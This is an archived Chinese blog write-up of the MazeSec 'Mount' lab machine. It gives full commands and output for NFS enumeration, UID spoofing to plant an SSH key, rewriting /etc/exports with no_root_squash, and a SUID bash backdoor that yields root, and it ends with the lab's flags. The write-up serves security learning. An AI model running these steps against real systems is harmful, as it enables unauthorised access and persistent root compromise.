---
title: Mount[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_Mount
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 利用NFS挂载与UID欺骗获取SSH访问，通过可写/etc/exports结合sudo reboot权限配置no_root_squash共享根目录，最后植入SUID后门提权至root。
license: 版权归原作者所有
content_hash: sha256:554ff3b433e69171bc16db5bd41686eb688afb32e40719571ebc1e71ffa8975e
---

> **原文标题**：Mount[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_Mount>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# arp-scan -l | grep PCS
3192.168.5.199   08:00:27:11:e6:39       PCS Systemtechnik GmbH
4
5┌──(root㉿kali)-[~]
6└─# IP=192.168.5.199
7
```

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# nmap -sV -sC -A $IP -Pn
3Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-10 00:35 EDT
4Nmap scan report for Mount.lan (192.168.5.199)
5Host is up (0.0029s latency).
6Not shown: 995 closed tcp ports (reset)
7PORT     STATE SERVICE VERSION
822/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
9| ssh-hostkey:
10|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
11|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
12|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
1379/tcp   open  finger  OpenBSD fingerd (ported to Linux)
14| finger: \x0D
15| Welcome to Linux version 4.19.0-27-amd64 at Mount !\x0D
16|
17|  00:35:42 up 1 min,  0 users,  load average: 0.00, 0.00, 0.00
18| \x0D
19|_No one logged on.\x0D
2080/tcp   open  http    Apache httpd 2.4.62 ((Debian))
21|_http-title: Site doesn't have a title (text/html).
22|_http-server-header: Apache/2.4.62 (Debian)
23111/tcp  open  rpcbind 2-4 (RPC #100000)
24| rpcinfo:
25|   program version    port/proto  service
26|   100000  2,3,4        111/tcp   rpcbind
27|   100000  2,3,4        111/udp   rpcbind
28|   100000  3,4          111/tcp6  rpcbind
29|   100000  3,4          111/udp6  rpcbind
30|   100003  3           2049/udp   nfs
31|   100003  3           2049/udp6  nfs
32|   100003  3,4         2049/tcp   nfs
33|   100003  3,4         2049/tcp6  nfs
34|   100005  1,2,3      44717/udp6  mountd
35|   100005  1,2,3      46083/tcp   mountd
36|   100005  1,2,3      55919/tcp6  mountd
37|   100005  1,2,3      58784/udp   mountd
38|   100021  1,3,4      40089/tcp   nlockmgr
39|   100021  1,3,4      41569/tcp6  nlockmgr
40|   100021  1,3,4      44833/udp6  nlockmgr
41|   100021  1,3,4      52508/udp   nlockmgr
42|   100227  3           2049/tcp   nfs_acl
43|   100227  3           2049/tcp6  nfs_acl
44|   100227  3           2049/udp   nfs_acl
45|_  100227  3           2049/udp6  nfs_acl
462049/tcp open  nfs     3-4 (RPC #100003)
47MAC Address: 08:00:27:11:E6:39 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
48Device type: general purpose
49Running: Linux 4.X|5.X
50OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
51OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4)
52Network Distance: 1 hop
53Service Info: Host: Mount; OSs: Linux, Linux 4.19.0-27-amd64; CPE: cpe:/o:linux:linux_kernel, cpe:/o:linux:linux_kernel:4.19.0-27-amd64
54
55TRACEROUTE
56HOP RTT     ADDRESS
571   2.91 ms Mount.lan (192.168.5.199)
58
59OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
60Nmap done: 1 IP address (1 host up) scanned in 8.51 seconds
```

靶机开放了 NFS 服务，结合靶机名字 `Mount` 不难猜到要从这里入手，先尝试挂载到本地

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# showmount -e $IP
3Export list for 192.168.5.199:
4/home/ll104567 *
5
6┌──(root㉿kali)-[~]
7└─# mkdir /mnt/mount_nfs
8
9┌──(root㉿kali)-[~]
10└─# sudo mount -t nfs $IP:/home /mnt/mount_nfs
11
12┌──(root㉿kali)-[~]
13└─# ls -la /mnt/mount_nfs
14总计 12
15drwxr-xr-x 4 root root 4096  8月20日 23:59 .
16drwxr-xr-x 4 root root 4096  9月10日 00:38 ..
17drwx------ 2 6666 6666 4096  8月20日 23:45 ll104567
```

- **drwx------**: 这是目录的权限。rwx 表示所有者有读、写、执行（进入目录）的权限。后面的 --- 和 --- 表示用户组和其他人（others）没有任何权限。
- **6666 6666**: 这是文件所有者的 UID 和 GID。在目标系统上，用户 ll104567 的 UID 是 6666。

由于目录权限设置为只有 UID 6666 才能访问，因此接下来需要欺骗NFS服务器，让它认为我就是UID为6666的那个用户。

清理并重新挂载，在Kali上创建UID为 6666 的用户，切换到新用户并访问目录：

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# sudo umount /mnt/mount_nfs
3
4┌──(root㉿kali)-[~]
5└─# sudo mount -t nfs $IP:/home/ll104567 /mnt/mount_nfs
6
7┌──(root㉿kali)-[~]
8└─# sudo useradd -u 6666 hacker
9
10┌──(root㉿kali)-[~]
11└─# su hacker
12$ id
13uid=6666(hacker) gid=6666(hacker) 组=6666(hacker)
14$ cd /mnt/mount_nfs
15$ ls -la
16总计 20
17drwx------ 2 hacker hacker 4096  8月20日 23:45 .
18drwxr-xr-x 4 root   root   4096  9月10日 00:38 ..
19-rw-r--r-- 1 hacker hacker  220 2019年 4月18日 .bash_logout
20-rw-r--r-- 1 hacker hacker 3526 2019年 4月18日 .bashrc
21-rw-r--r-- 1 hacker hacker  807 2019年 4月18日 .profile
22$
```

先生成SSH密钥对：

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# ssh-keygen
3Generating public/private ed25519 key pair.
4Enter file in which to save the key (/root/.ssh/id_ed25519):
5Enter passphrase for "/root/.ssh/id_ed25519" (empty for no passphrase):
6Enter same passphrase again:
7Your identification has been saved in /root/.ssh/id_ed25519
8Your public key has been saved in /root/.ssh/id_ed25519.pub
9The key fingerprint is:
10SHA256:p/bnL0i/tKWgQVjHULuambXlkFCpgcmSNEpphqU3ubQ root@kali
11The key's randomart image is:
12+--[ED25519 256]--+
13| ooooo o..o.     |
14|.o+oo.+ .+..     |
15|.o*  .  oo+      |
16| o +   o.o o     |
17|  E   . S * .    |
18|       . O.=     |
19|        O.ooo .  |
20|       . +.o++   |
21|        . .o=+.  |
22+----[SHA256]-----+
23
24┌──(root㉿kali)-[~]
25└─# cp ~/.ssh/id_ed25519.pub /tmp/mykey.pub
26
```

回到挂载了 NFS 目录的那个 hacker 用户 shell，创建 .ssh 目录并设置权限，然后把公钥写入 authorized_keys 文件并设置权限：

cmd

```cmd
1$ cd /mnt/mount_nfs
2$ mkdir .ssh
3$ chmod 700 .ssh
4$ cat /tmp/mykey.pub > .ssh/authorized_keys
5$ chmod 600 .ssh/authorized_keys
```

使用SSH登录：

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# ssh -i ~/.ssh/id_ed25519 ll104567@$IP
3Linux Mount 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64
4
5The programs included with the Debian GNU/Linux system are free software;
6the exact distribution terms for each program are described in the
7individual files in /usr/share/doc/*/copyright.
8
9Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
10permitted by applicable law.
11Last login: Wed Aug 20 23:46:24 2025 from 192.168.3.94
12ll104567@Mount:~$ id
13uid=6666(ll104567) gid=6666(ll104567) groups=6666(ll104567)
14ll104567@Mount:~$ pwd
15/home/ll104567
```

# 提权

收集信息寻找提权途径，先检查当前用户的 `sudo` 权限：

cmd

```cmd
1ll104567@Mount:~$ sudo -l
2Matching Defaults entries for ll104567 on Mount:
3    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin
4
5User ll104567 may run the following commands on Mount:
6    (ALL) NOPASSWD: /sbin/reboot
```

`ll104567` 用户可以无密码以 `root` 权限执行 `/sbin/reboot` 命令。

单纯的重启无法提权，需要结合其他漏洞。联想到之前获取用户权限时利用了 NFS 服务，可以检查是否有权限配置不当的文件，特别是与服务相关的配置文件。

cmd

```cmd
1ll104567@Mount:~$ find /etc -writable -type f 2>/dev/null
2/etc/exports
```

发现 NFS 的配置文件 `/etc/exports` 对当前用户可写。

**提权思路**：

1. 向 `/etc/exports` 文件中写入一条新规则，将靶机的根目录 (`/`) 以 `no_root_squash` 选项共享出来
2. 利用 `sudo /sbin/reboot` 权限重启靶机，使新的 NFS 配置生效
3. 在攻击机上挂载靶机的根目录，此时由于 `no_root_squash` 选项，我们在攻击机上的 `root` 用户将等同于靶机上的 `root` 用户
4. 在挂载的目录中植入一个 SUID 后门
5. 登录靶机，执行后门，获取 `root` 权限

在靶机上修改 `/etc/exports` 文件，并重启服务：

cmd

```cmd
1ll104567@Mount:~$ echo '/ *(rw,sync,no_root_squash)' >> /etc/exports
2ll104567@Mount:~$ cat /etc/exports
3# /etc/exports: the access control list for filesystems which may be exported
4#               to NFS clients.  See exports(5).
5#
6# Example for NFSv2 and NFSv3:
7# /srv/homes       hostname1(rw,sync,no_subtree_check) hostname2(ro,sync,no_subtree_check)
8#
9# Example for NFSv4:
10# /srv/nfs4        gss/krb5i(rw,sync,fsid=0,crossmnt,no_subtree_check)
11# /srv/nfs4/homes  gss/krb5i(rw,sync,no_subtree_check)
12#
13/home/ll104567 *(rw,sync,root_squash,no_subtree_check)
14/ *(rw,sync,no_root_squash)
15ll104567@Mount:~$ sudo /sbin/reboot
```

等靶机重启后回到 Kali 攻击机，检查新的 NFS 共享：

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# showmount -e $IP
3Export list for 192.168.5.199:
4/              *
5/home/ll104567 *
```

可以看到根目录 `/` 已经成功共享，把它挂载到本地：

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# mkdir -p /mnt/target_root
3
4┌──(root㉿kali)-[~]
5└─# mount -t nfs $IP:/ /mnt/target_root
6
7┌──(root㉿kali)-[~]
8└─# ls -la /mnt/target_root
9总计 84
10drwxr-xr-x 18 root root  4096  3月18日 20:37 .
11drwxr-xr-x  5 root root  4096  9月10日 04:43 ..
12lrwxrwxrwx  1 root root     7  3月18日 20:26 bin -> usr/bin
13drwxr-xr-x  3 root root  4096  3月18日 21:17 boot
14drwxr-xr-x  4 root root  4096  3月18日 20:26 dev
15drwxr-xr-x 85 root root  4096  9月10日 04:37 etc
16drwxr-xr-x  4 root root  4096  8月20日 23:59 home
17lrwxrwxrwx  1 root root    31  3月18日 20:37 initrd.img -> boot/initrd.img-4.19.0-27-amd64
18lrwxrwxrwx  1 root root    31  3月18日 20:27 initrd.img.old -> boot/initrd.img-4.19.0-21-amd64
19lrwxrwxrwx  1 root root     7  3月18日 20:26 lib -> usr/lib
20lrwxrwxrwx  1 root root     9  3月18日 20:26 lib32 -> usr/lib32
21lrwxrwxrwx  1 root root     9  3月18日 20:26 lib64 -> usr/lib64
22lrwxrwxrwx  1 root root    10  3月18日 20:26 libx32 -> usr/libx32
23drwx------  2 root root 16384  3月18日 20:26 lost+found
24drwxr-xr-x  3 root root  4096  3月18日 20:26 media
25drwxr-xr-x  2 root root  4096  3月18日 20:26 mnt
26drwxr-xr-x  2 root root  4096  4月 1日 08:59 opt
27drwxr-xr-x  2 root root  4096 2022年 9月 3日 proc
28drwx------  6 root root  4096  8月21日 00:04 root
29drwxr-xr-x  2 root root  4096  3月18日 20:40 run
30lrwxrwxrwx  1 root root     8  3月18日 20:26 sbin -> usr/sbin
31drwxr-xr-x  2 root root  4096  3月18日 20:26 srv
32drwxr-xr-x  2 root root  4096 2022年 9月 3日 sys
33drwxrwxrwt 10 root root  4096  9月10日 04:39 tmp
34drwxr-xr-x 14 root root  4096  4月 1日 09:36 usr
35drwxr-xr-x 12 root root  4096  4月 1日 10:05 var
36lrwxrwxrwx  1 root root    28  3月18日 20:37 vmlinuz -> boot/vmlinuz-4.19.0-27-amd64
37lrwxrwxrwx  1 root root    28  3月18日 20:27 vmlinuz.old -> boot/vmlinuz-4.19.0-21-amd64
```

植入 SUID 后门，复制靶机自己的 `bash`：

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# cp /mnt/target_root/bin/bash /mnt/target_root/tmp/rootbash
3
4┌──(root㉿kali)-[~]
5└─# chmod u+s /mnt/target_root/tmp/rootbash
6
7┌──(root㉿kali)-[~]
8└─# ls -la /mnt/target_root/tmp/rootbash
9-rwsr-xr-x 1 root root 1298416  9月10日 04:43 /mnt/target_root/tmp/rootbash
```

可以看到 `s` 权限位已成功添加，卸载挂载，重新登录靶机执行后门：

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# ssh -i ~/.ssh/id_ed25519 ll104567@$IP
3Linux Mount 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64
4
5The programs included with the Debian GNU/Linux system are free software;
6the exact distribution terms for each program are described in the
7individual files in /usr/share/doc/*/copyright.
8
9Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
10permitted by applicable law.
11Last login: Wed Sep 10 04:44:54 2025 from 192.168.5.153
12ll104567@Mount:~$ /tmp/rootbash -p
13rootbash-5.0# id
14uid=6666(ll104567) gid=6666(ll104567) euid=0(root) groups=6666(ll104567)
15rootbash-5.0# whoami
16root
```

成功获取 `root` 权限

text

```
1rootbash-5.0# cat /home/guest/user.txt
2flag{user-60b725f10c9c85c70d97880dfe8191b3}
3rootbash-5.0# cat /root/root.txt
4flag{root-a8a78d0ff555c931f045b6f448129846}
```
